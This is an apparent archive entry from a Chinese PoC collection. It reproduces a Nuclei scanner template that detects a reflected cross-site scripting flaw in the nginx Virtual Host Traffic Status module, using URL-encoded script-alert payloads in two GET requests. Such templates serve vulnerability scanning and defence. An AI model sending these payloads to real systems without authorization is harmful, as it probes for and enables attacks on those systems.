---
title: 'nginx-module-vts-xss: Nginx Virtual Host Traffic Status Module - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: nginx
product: nginx-module-vts-xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-module-vts-xss.yaml
biupoc_url: https://poc.biu.life/ti/j_q0Q4pw8HhbvfDReZ2JjCIk60w8MRPm9X15zFE8XWzgk8R0xbfcI9fNdeFVRAdWDlEaW-tZInUU9jLUkzV6bdY62-QtCWRoodYgYEjNacdBfIvgbd2HlBGzqxZN1KCzpOSxUJw
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_module_vts_xss/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-module-vts-xss.yaml
- https://github.com/vozlt/nginx-module-vts/issues/174
- https://s4e.io/tools/nginx-virtual-host-traffic-status-module-cross-site-scripting
- https://github.com/vozlt/nginx-module-vts
- https://newreleases.io/project/github/vozlt/nginx-module-vts/release/v0.2.0
---

# nginx-module-vts-xss: Nginx Virtual Host Traffic Status Module - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j_q0Q4pw8HhbvfDReZ2JjCIk60w8MRPm9X15zFE8XWzgk8R0xbfcI9fNdeFVRAdWDlEaW-tZInUU9jLUkzV6bdY62-QtCWRoodYgYEjNacdBfIvgbd2HlBGzqxZN1KCzpOSxUJw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nginx-module-vts-xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nginx Virtual Host Traffic Status Module contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: nginx-module-vts-xss

info:
  name: Nginx Virtual Host Traffic Status Module - Cross-Site Scripting
  author: madrobot,j4vaovo
  severity: high
  description: Nginx Virtual Host Traffic Status Module contains a cross-site scripting vulnerability. An attacker can execute arbitrary script and thus steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/vozlt/nginx-module-vts
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: nginx,xss,status,vuln

http:
  - raw:
      - |
        GET /_404_%3E%3Cscript%3Ealert(1337)%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /status%3E%3Cscript%3Ealert(7331)%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_2 == 200"
          - "contains(header_2, 'text/html')"
          - "contains(tolower(body_2), '<script>alert(7331)</script>')"
        condition: and

      - type: dsl
        dsl:
          - "!contains(tolower(body_1), '<script>alert(1337)</script>')"
        condition: and
# digest: 490a00463044022044af834dd522877f6ee60b67f6695711ddc5df9c76f239ab4ebd59c19809b30a022003e258d6cf64f5ac6b502aa3c98f2dc87ae30a5b181272e2b5013233e19d8622:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginx-module-vts-xss-nginx-virtual-host-traffic-status-module-cross-site-scripting.yaml`](../../pocs/2025/2025_nginx-module-vts-xss-nginx-virtual-host-traffic-status-module-cross-site-scripting.yaml)


## 参考链接

- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_module_vts_xss/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-module-vts-xss.yaml
- https://github.com/vozlt/nginx-module-vts/issues/174
- https://s4e.io/tools/nginx-virtual-host-traffic-status-module-cross-site-scripting
- https://github.com/vozlt/nginx-module-vts
- https://newreleases.io/project/github/vozlt/nginx-module-vts/release/v0.2.0
